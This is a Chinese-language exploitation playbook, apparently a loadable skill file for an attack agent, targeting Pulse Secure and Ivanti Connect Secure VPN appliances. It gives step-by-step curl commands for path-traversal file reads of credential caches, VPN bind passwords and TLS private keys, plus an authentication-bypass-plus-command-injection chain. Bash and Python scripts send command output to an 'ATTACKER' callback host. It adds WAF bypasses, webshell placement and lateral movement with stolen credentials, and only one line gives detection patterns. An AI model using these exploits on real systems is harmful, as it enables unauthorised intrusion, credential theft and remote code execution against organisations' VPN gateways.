---
title: Pulse Secure / Ivanti Connect Secure 漏洞利用
categories: ["web"]
topics: ["Pulse Secure 任意文件读取", "Ivanti 认证绕过与 RCE", "dana-na 端点探测", "SSL VPN 凭据落盘"]
signals: ["pulse secure", "ivanti", "dana-na", "connect secure", "pulse connect"]
load_when: 目标出现 Pulse Secure/Ivanti Connect Secure 登录页、/dana-na/ 路径、DSID Cookie 或 /dana/home/ 入口时加载
---

# Pulse Secure / Ivanti Connect Secure 漏洞利用

> **适用版本**：Pulse Connect Secure 8.1R1–9.1R18、Ivanti Connect Secure 9.x/22.x（CVE-2023-46805 与 CVE-2024-21887 影响 9.1R1–9.1R18、22.x）；Pulse Secure 8.1–9.1（CVE-2019-11510、CVE-2021-22893）
> **最后更新**：2026-12-06
> **覆盖**：CVE-2019-11510 任意文件读取、CVE-2021-22893 认证绕过、CVE-2023-46805 + CVE-2024-21887 组合 RCE、会话与凭据落盘位置、检测与利用链
> **参考**：Ivanti 安全公告、NVD、CISA 公告、公开 PoC（详见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：登录页标题 `Pulse Secure` 或 `Ivanti Connect Secure`，路径前缀 `/dana-na/`，Cookie `DSID`/`DSPREAUTH`，静态资源 `/dana-na/auth/url_default/welcome.cgi`，页面底部含 `Pulse Secure LLC` 版权。

5 分钟命令清单（bash）：

```bash
# 1. 指纹
curl -sk https://TARGET/ | grep -Eio 'pulse secure|ivanti|dana-na|connect secure'
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://TARGET/dana-na/auth/url_default/welcome.cgi
# 2. CVE-2019-11510 特征路径
curl -sk 'https://TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../../etc/passwd?/dana/html5acc/guacamole/'
# 3. CVE-2023-46805 认证绕过（访问仅管理员可见的 API）
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection'
# 4. 版本探测
curl -sk https://TARGET/dana-na/auth/url_default/welcome.cgi | grep -Eio 'version[^<]{0,40}|9\.[0-9]R[0-9]+'
```

| 现象 | 推断 |
| --- | --- |
| `/dana-na/../dana/html5acc/guacamole/../../..` 返回 `/etc/passwd` 内容 | CVE-2019-11510 任意文件读，可读配置与凭据 |
| `/api/v1/totp/user-backup-code/../../system/...` 返回 200 而非 403 | CVE-2023-46805 路径穿越认证绕过有效 |
| 上述绕过 + `/api/v1/system/maintenance/archiving/cloud-server-test-connection` 可 POST 命令 | CVE-2024-21887 命令注入，组合即未授权 RCE |
| 登录页含 `9.1R` 且 ≥R18 或 22.x 高 build | 大概率已修补，转读版本精确比对 |
| `/dana/home/index.cgi` 直接 200 且显示用户名 | 已有有效 DSID，可能可复用会话 |

## 核心知识点

### CVE-2019-11510：任意文件读取
`/dana-na/../dana/html5acc/guacamole/` 之后的路径参数被拼接进文件读取逻辑，未做规范化，可读任意文件。核心目标：
- `/data/runtime/mtmp/system`：会话与运行时数据
- `/data/runtime/mtmp/lmdb/dataa/data.mdb`：**LDAP/本地用户明文口令缓存**（最常被提取）
- `/etc/passwd`、`/etc/hosts`：验证读取能力
- `/home/runtime/debuglog/...`：调试日志，可能含凭据
- `/data/webserver/...`：证书私钥 `server.pem`

公开 PoC 常见形态：
```bash
curl -sk --path-as-is "https://TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../../data/runtime/mtmp/lmdb/dataa/data.mdb?/dana/html5acc/guacamole/"
```
注意 `?/dana/html5acc/guacamole/` 后缀是为了满足后端路径解析，不可省略。

### CVE-2021-22893：认证绕过（多漏洞组合）
Ivanti/Pulse 在 2021 年披露 4 个在野利用漏洞（含 CVE-2021-22893、22894 等），核心是**认证绕过 + 后利用**。攻击者通过特制请求绕过 `DSID` 校验，访问受保护端点并上传 webshell（常见落点 `/home/runtime/tmp/`、`/data/runtime/mtmp/`）。在野样本多用 HTTP/2 与伪造 `Content-Length` 绕过检测（**需实测**具体端点，公开细节有限）。

### CVE-2023-46805 + CVE-2024-21887：组合 RCE
- **CVE-2023-46805（认证绕过）**：`/api/v1/totp/user-backup-code/../../<任意受保护路径>`，`/api/v1/` 前缀让中间件跳过认证，`../` 把请求重定向到内部端点
- **CVE-2024-21887（命令注入）**：`/api/v1/system/maintenance/archiving/cloud-server-test-connection` 的 `host`/`port` 参数被拼进 `curl`/`nc` 命令，注入 `;`、`$()`、反引号
- 组合：未授权 POST 到该端点即执行命令；公开 PoC 用 `host` 字段注入 `;id;`，并通过 `--proxy` 或直接响应判断回显（多数无回显，需带外）

典型请求：
```http
POST /api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection HTTP/1.1
Host: TARGET
Content-Type: application/json

{"type":"","host":"127.0.0.1;id;","port":443}
```

### 会话与凭据落盘位置（横向关键）
| 路径 | 内容 |
| --- | --- |
| `/data/runtime/mtmp/lmdb/dataa/data.mdb` | 用户明文口令/哈希缓存（11510 主目标） |
| `/data/runtime/mtmp/system` | 运行时配置与会话 |
| `/home/runtime/debuglog/*` | 调试日志，含认证事件与部分凭据 |
| `/data/webserver/` | TLS 私钥与证书 |
| `/data/vpn/...conf` | VPN 配置，含 LDAP/AD bind 口令 |
| `/var/log/` | `auth.log`、`access.log`，用于检测 |

### 版本指纹与端点清单
- `/dana-na/auth/url_default/welcome.cgi`：标准登录入口
- `/dana-na/auth/url_admin/welcome.cgi`：管理登录
- `/dana/home/index.cgi`：认证后门户
- `/dana-na/meetingaccess`、`/dana-na/rdpaccess`：HTML5 代理入口
- 版本：登录页内嵌 `<meta name="version">` 或 `/dana-na/auth/url_default/welcome.cgi` 的 `Last-Modified`；管理面 `/admin/` 需凭据
- `DSID` 与 `DSPREAUTH` Cookie 是会话核心；`DSID` 有效即可访问 `/dana/home/`

## 攻击链与解题流程

### Step 1：指纹与版本判定
**目的**：确定走 11510（2019）还是 46805+21887（2023/2024）路线。
**命令**：
```bash
curl -sk -D- https://TARGET/ -o /dev/null | head -15
curl -sk https://TARGET/dana-na/auth/url_default/welcome.cgi | grep -Eio 'ivanti|pulse|9\.[0-9]R[0-9]+|22\.[0-9]'
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/dana-na/auth/url_admin/welcome.cgi
```
**前提**：网络可达。
**失败分支**：404 → 试 `/dana-na/`、`/dana-na/auth/url_0/welcome.cgi`；全站 403 → 可能前置 WAF，转 HTTP/1.0。

### Step 2：验证任意文件读（CVE-2019-11510）
**目的**：确认路径穿越可用并读到第一个有效文件。
**命令**：
```bash
curl -sk --path-as-is 'https://TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../../etc/passwd?/dana/html5acc/guacamole/'
```
**前提**：Pulse Secure 8.1–9.1，未打 2021/2023 补丁。
**失败分支**：返回欢迎页 HTML → `../` 深度不对，增减层级；返回 400 → 去掉 `--path-as-is` 或用 `%2e%2e%2f`。

### Step 3：提取凭据库
**目的**：拿明文账号，直接登录或横向。
**命令**：
```bash
# 主目标：lmdb 凭据缓存
curl -sk --path-as-is 'https://TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../../data/runtime/mtmp/lmdb/dataa/data.mdb?/dana/html5acc/guacamole/' -o data.mdb
strings -n 6 data.mdb | grep -Ei 'user|pass' | head -40
# 会话文件
curl -sk --path-as-is 'https://TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../../data/runtime/mtmp/system?/dana/html5acc/guacamole/' -o rt_system
strings rt_system | head -40
```
**前提**：跨目录实例一致（同版本集群共享）。
**失败分支**：`data.mdb` 为空 → 换 `lmdb/dataa/` 下其他文件；`strings` 无明文 → 版本用了加密存储，改读 `/data/vpn/*.conf` 的 bind 口令。

### Step 4：组合 RCE（46805 + 21887）
**目的**：从读文件升级到命令执行（无凭据）。
**命令**：
```bash
# 先验证绕过（应 200）
curl -sk -o /dev/null -w '%{http_code}\n' \
  'https://TARGET/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection'
# 再注入（带外更好用）
curl -sk -X POST \
  'https://TARGET/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection' \
  -H 'Content-Type: application/json' \
  -d '{"type":"","host":"127.0.0.1;curl http://ATTACKER/$(id|base64);","port":443}'
```
**前提**：9.1R1–9.1R18 / 22.x 未打 2024-01 补丁；出网可达带外服务器。
**失败分支**：POST 返回 500 但无外连 → 注入字符被过滤，试 `$()`、反引号、`%0a`；完全无响应 → 该端点不存在，试 `/api/v1/system/maintenance/archiving/...` 其他子路径。

### Step 5：后利用与横向
**目的**：从设备跳进内网，保持访问。
**命令**：
```bash
# 用泄露凭据登录拿 DSID
curl -sk -c jar -X POST 'https://TARGET/dana-na/auth/url_default/login.cgi' \
  -d 'tz_offset=0&username=U&password=P&realm=Users&btnSubmit=Sign+In'
curl -sk -b jar 'https://TARGET/dana/home/index.cgi' | head
# 读 VPN 配置找内网网段
curl -sk --path-as-is 'https://TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../../data/vpn/...conf?/dana/html5acc/guacamole/'
```
**前提**：已有凭据或 RCE。
**失败分支**：登录返回 `failed` → 口令已过期/被改；会话立刻失效 → 设备有并发限制，降频重试。

## 常见变体与绕过

- **11510 路径变体**：`../` 深度不同、`%2e%2e/`、`..%2f`、去掉 `?/dana/html5acc/guacamole/` 后缀（多数版本必须保留）
- **46805 路径变体**：`/api/v1/totp/user-backup-code/../../`、`/api/v1/ccf/../../`、`%2e%2e%2f` 编码、双写 `....//`
- **21887 注入变体**：`host` 字段用 `;`、`|`、`$()`、反引号、换行 `%0a`；`port` 字段也可注入；部分版本要求 `type` 非空
- **WAF 绕过**：HTTP/2 替代 HTTP/1.1、`Content-Length` 与实际体不一致、分块传输、去掉 `Accept` 头
- **CVE-2021-22893 变体**：特制 `Cookie: DSID=...` 与 `X-Forwarded-For` 组合绕过；后利用落地 webshell 到 `/home/runtime/tmp/`（**需实测**）
- **会话固定**：先 GET 拿 `DSID`，再带此 Cookie 登录，部分版本不复位会话 ID

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | ≥7.68 | 手工验证（必须支持 `--path-as-is`） |
| nmap | ≥7.90 | 端口/指纹 |
| nuclei | ≥3.0 | CVE 模板验证 |
| python3 | ≥3.8 | 批量读文件、解析 mdb |
| strings (binutils) | 任意 | 从二进制提取凭据 |

### 模板 1：11510 任意文件读
```bash
#!/usr/bin/env bash
# usage: ./p11510.sh https://TARGET /etc/passwd
T="$1"; F="$2"
P="$T/dana-na/../dana/html5acc/guacamole/../../../../../../../../${F#/}?/dana/html5acc/guacamole/"
curl -sk --path-as-is "$P"
```

### 模板 2：46805 + 21887 组合验证
```python
#!/usr/bin/env python3
import sys, json, requests, urllib3
urllib3.disable_warnings()
T = sys.argv[1].rstrip("/"); CB = sys.argv[2]  # 带外地址
BYP = "/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection"
s = requests.Session(); s.verify = False
r = s.get(T + BYP, timeout=10)
print("[*] bypass status:", r.status_code)
if r.status_code not in (200, 500):
    print("[-] 未绕过认证，目标可能已修补"); sys.exit(0)
cmd = f"127.0.0.1;curl {CB}/$(id|base64 -w0);"
body = {"type": "", "host": cmd, "port": 443}
r2 = s.post(T + BYP, data=json.dumps(body),
            headers={"Content-Type": "application/json"}, timeout=15)
print("[*] inject status:", r2.status_code, "body:", r2.text[:200])
print("[*] 检查带外服务器是否收到 /$(id|base64) 请求")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用浏览器/普通 curl 访问 11510 路径 | 返回欢迎页，看不到文件内容 | 必须 `--path-as-is`，否则客户端归一化 `../` |
| 漏掉 `?/dana/html5acc/guacamole/` 后缀 | 400 或空响应 | 保留后缀，放在被读文件路径之后 |
| 把 46805 的 500 当失败 | 返回 500 就放弃 | 500 常表示绕过成功但参数错误，继续注入并看带外 |
| 21887 无回显就判定无效 | 响应为空 | 必须用带外（DNS/HTTP）验证，不能只看响应体 |
| 混淆 Pulse Secure 与 Ivanti 品牌 | 标题是 Ivanti 就以为不受影响 | 二者同一产品线，版本号（9.1R/22.x）才是判据 |
| 忽略会话并发限制 | 多次登录后账号锁死 | 降低请求频率，检查 `auth.log` 的失败计数 |

## 进阶方向

- **lmdb 结构解析**：`data.mdb` 的 B+ 树布局，写解析器直接提取 `user → password` 映射，而非依赖 `strings`
- **CVE-2021-22893 在野样本复现**：结合 HTTP/2 与 `Content-Length` 混淆，构造绕过检测的 webshell 上传（**仅推测**细节）
- **Ivanti 后续 CVE**：CVE-2024-21893（SAML 路径穿越，可配合 21887 无认证 RCE）、CVE-2025-0282（堆溢出），持续跟踪
- **证书私钥滥用**：读 `/data/webserver/server.pem` 后伪造合法 TLS，做中间人与域内信任滥用
- **检测工程**：在 `access.log` 中匹配 `/api/v1/.*\.\./`、`/dana-na/\.\./`，作为高置信 IOC

## 参考来源

1. Ivanti 安全公告 CVE-2023-46805 / CVE-2024-21887 — https://forums.ivanti.com/s/article/KB-CVE-2023-46805-Authentication-Bypass-CVE-2024-21887-Command-Injection（访问于 2026-12-06）
2. NVD CVE-2019-11510 — https://nvd.nist.gov/vuln/detail/CVE-2019-11510（访问于 2026-12-06）
3. NVD CVE-2021-22893 — https://nvd.nist.gov/vuln/detail/CVE-2021-22893（访问于 2026-12-06）
4. NVD CVE-2024-21887 — https://nvd.nist.gov/vuln/detail/CVE-2024-21887（访问于 2026-12-06）
5. CISA 关于 Ivanti 漏洞的紧急指令 — https://www.cisa.gov/news-events/directives/ed-24-01（访问于 2026-12-06）
6. CISA 关于 Pulse Secure 的公告 AA21-092A — https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-092a（访问于 2026-12-06）
7. Project Discovery nuclei 模板库 — https://github.com/projectdiscovery/nuclei-templates（访问于 2026-12-06）
8. 公开 PoC 集合（CVE-2019-11510）— https://github.com/projectzeroindia/CVE-2019-11510（访问于 2026-12-06）
9. Ivanti Connect Secure 版本与补丁说明 — https://help.ivanti.com/ps/help/en_US/ICSRN/22.x/rn.htm（访问于 2026-12-06）
